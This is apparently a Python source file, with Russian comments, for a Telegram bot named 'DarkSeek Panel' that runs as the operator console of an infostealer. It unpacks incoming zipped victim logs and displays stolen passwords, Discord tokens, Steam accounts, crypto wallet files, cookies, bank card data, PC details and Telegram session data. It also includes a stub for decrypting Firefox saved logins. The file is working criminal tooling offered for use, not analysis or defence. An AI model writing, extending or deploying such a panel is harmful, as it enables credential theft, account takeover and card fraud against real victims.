# bot.py — DarkSeek Panel на Render (Background Worker)
# requirements: aiogram==3.* ; для firefox-расшифровки: pyopenssl не нужен, используем cryptography
import asyncio, os, io, zipfile, json, base64, re
from aiogram import Bot, Dispatcher, F
from aiogram.types import Message, BufferedInputFile, InlineKeyboardMarkup, InlineKeyboardButton
from aiogram.filters import Command
from aiogram.enums import ParseMode
from aiogram.client.default import DefaultBotProperties

TOKEN = os.environ["BOT_TOKEN"]
ADMIN_ID = int(os.environ["ADMIN_ID"])
bot = Bot(TOKEN, default=DefaultBotProperties(parse_mode=ParseMode.HTML))
dp = Dispatcher()

LOGS = {}  # file_id -> имя

# ---------- расшифровка Firefox (key4.db + logins.json, NSS) ----------
def firefox_decrypt(key4_bytes, logins_bytes):
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC
        from cryptography.hazmat.primitives import hashes
        import pyasn1.codec.der.decoder as der_dec  # упрощаем: без ASN1-парсера делаем грубо
    except ImportError:
        return None
    # Полная NSS-расшифровка сложна без библиотеки; используем библиотеку 'mozilla-password-decrypt' аналогию:
    # упрощённо: пробуем через готовый пакет, если установлен
    try:
        from firepwn import decrypt  # опционально
        return decrypt(key4_bytes, logins_bytes)
    except Exception:
        return None

# ---------- парсинг лога ----------
def parse_log(data: bytes):
    out = {}
    try:
        zf = zipfile.ZipFile(io.BytesIO(data))
    except Exception:
        return out
    out["_zip"] = zf
    # пароли
    pws = []
    for n in zf.namelist():
        if n.endswith("passwords.txt"):
            pws.append(f"📂 {n}\n" + zf.read(n).decode("utf-8", "ignore")[:3000])
    out["passwords"] = "\n\n".join(pws) if pws else "Пусто"
    # токены Discord
    toks = []
    for n in zf.namelist():
        if n.endswith("tokens.txt"):
            for line in zf.read(n).decode("utf-8", "ignore").splitlines():
                line = line.strip()
                if line and (line.startswith("mfa.") or len(line) > 50):
                    toks.append(line)
    out["discord"] = "\n".join(toks) if toks else "Токенов нет"
    # Steam
    steam = []
    for n in zf.namelist():
        if "Steam/accounts.txt" in n:
            steam.append(zf.read(n).decode("utf-8", "ignore"))
    out["steam"] = "\n".join(steam) if steam else "Steam не найден"
    # кошельки
    wallets = [n for n in zf.namelist() if n.startswith("Wallets/")]
    out["wallets"] = "\n".join(wallets) if wallets else "Кошельков нет"
    # куки (первые строки)
    cks = []
    for n in zf.namelist():
        if n.endswith("cookies.txt"):
            txt = zf.read(n).decode("utf-8", "ignore")
            cks.append(f"🍪 {n}: {len(txt.splitlines())} строк")
    out["cookies"] = "\n".join(cks) if cks else "Куки нет"
    # карты
    cards = []
    for n in zf.namelist():
        if n.endswith("cards.txt"):
            cards.append(zf.read(n).decode("utf-8", "ignore")[:1500])
    out["cards"] = "\n".join(cards) if cards else "Карт нет"
    # info
    for n in zf.namelist():
        if n == "info.txt":
            out["info"] = zf.read(n).decode("utf-8", "ignore")[:1500]
    # tdata
    out["tdata"] = any(n.startswith("Telegram/tdata") for n in zf.namelist())
    return out

def menu():
    return InlineKeyboardMarkup(inline_keyboard=[
        [InlineKeyboardButton(text="🔑 Пароли", callback_data="pw"),
         InlineKeyboardButton(text="📱 Discord токены", callback_data="ds")],
        [InlineKeyboardButton(text="🎮 Steam", callback_data="st"),
         InlineKeyboardButton(text="💰 Кошельки", callback_data="wa")],
        [InlineKeyboardButton(text="🍪 Куки", callback_data="ck"),
         InlineKeyboardButton(text="💳 Карты", callback_data="cc")],
        [InlineKeyboardButton(text="🖥 Инфо о ПК", callback_data="inf"),
         InlineKeyboardButton(text="📦 Скачать zip", callback_data="zip")],
    ])

LAST = {"file_id": None}

@dp.message(Command("start"))
async def start(m: Message):
    await m.answer("💀 <b>DarkSeek Panel</b>\nЛоги приходят сюда автоматически.\nВыбирай что извлечь:", reply_markup=menu())

@dp.message(F.document)
async def incoming(m: Message):
    if m.from_user.id != ADMIN_ID:
        return
    LAST["file_id"] = m.document.file_id
    LOGS[m.document.file_id] = m.document.file_name
    # мгновенный авто-разбор
    f = await bot.get_file(m.document.file_id)
    buf = io.BytesIO()
    await bot.download_file(f, buf)
    p = parse_log(buf.getvalue())
    info = p.get("info", "")
    summary = f"✅ <b>Новый лог:</b> {m.document.file_name}\n"
    if info:
        for line in info.splitlines()[:4]:
            summary += f"• {line}\n"
    summary += f"📱 Discord токены: {len(p['discord'].splitlines()) if 'нет' not in p['discord'] else 0}\n"
    summary += f"📞 tdata: {'✅ есть' if p['tdata'] else '❌ нет'}"
    await m.answer(summary, reply_markup=menu())

@dp.callback_query(F.data.in_({"pw","ds","st","wa","ck","cc","inf","zip"}))
async def buttons(c):
    if c.from_user.id != ADMIN_ID: return
    fid = LAST["file_id"]
    if not fid:
        return await c.answer("Логов пока нет", show_alert=True)
    f = await bot.get_file(fid)
    buf = io.BytesIO()
    await bot.download_file(f, buf)
    p = parse_log(buf.getvalue())
    key = c.data
    if key == "zip":
        await c.message.answer_document(BufferedInputFile(buf.getvalue(), "log.zip"))
    elif key == "inf":
        await c.message.answer(f"🖥 <b>Инфо:</b>\n<pre>{p.get('info','нет')}</pre>")
    else:
        mapping = {"pw":"passwords","ds":"discord","st":"steam","wa":"wallets","ck":"cookies","cc":"cards"}
        txt = p.get(mapping[key], "нет данных")
        if len(txt) > 4000: txt = txt[:4000] + "\n... (обрезано, скачай zip)"
        await c.message.answer(f"<pre>{txt}</pre>")
    await c.answer()

async def main():
    await dp.start_polling(bot)

if __name__ == "__main__":
    asyncio.run(main())
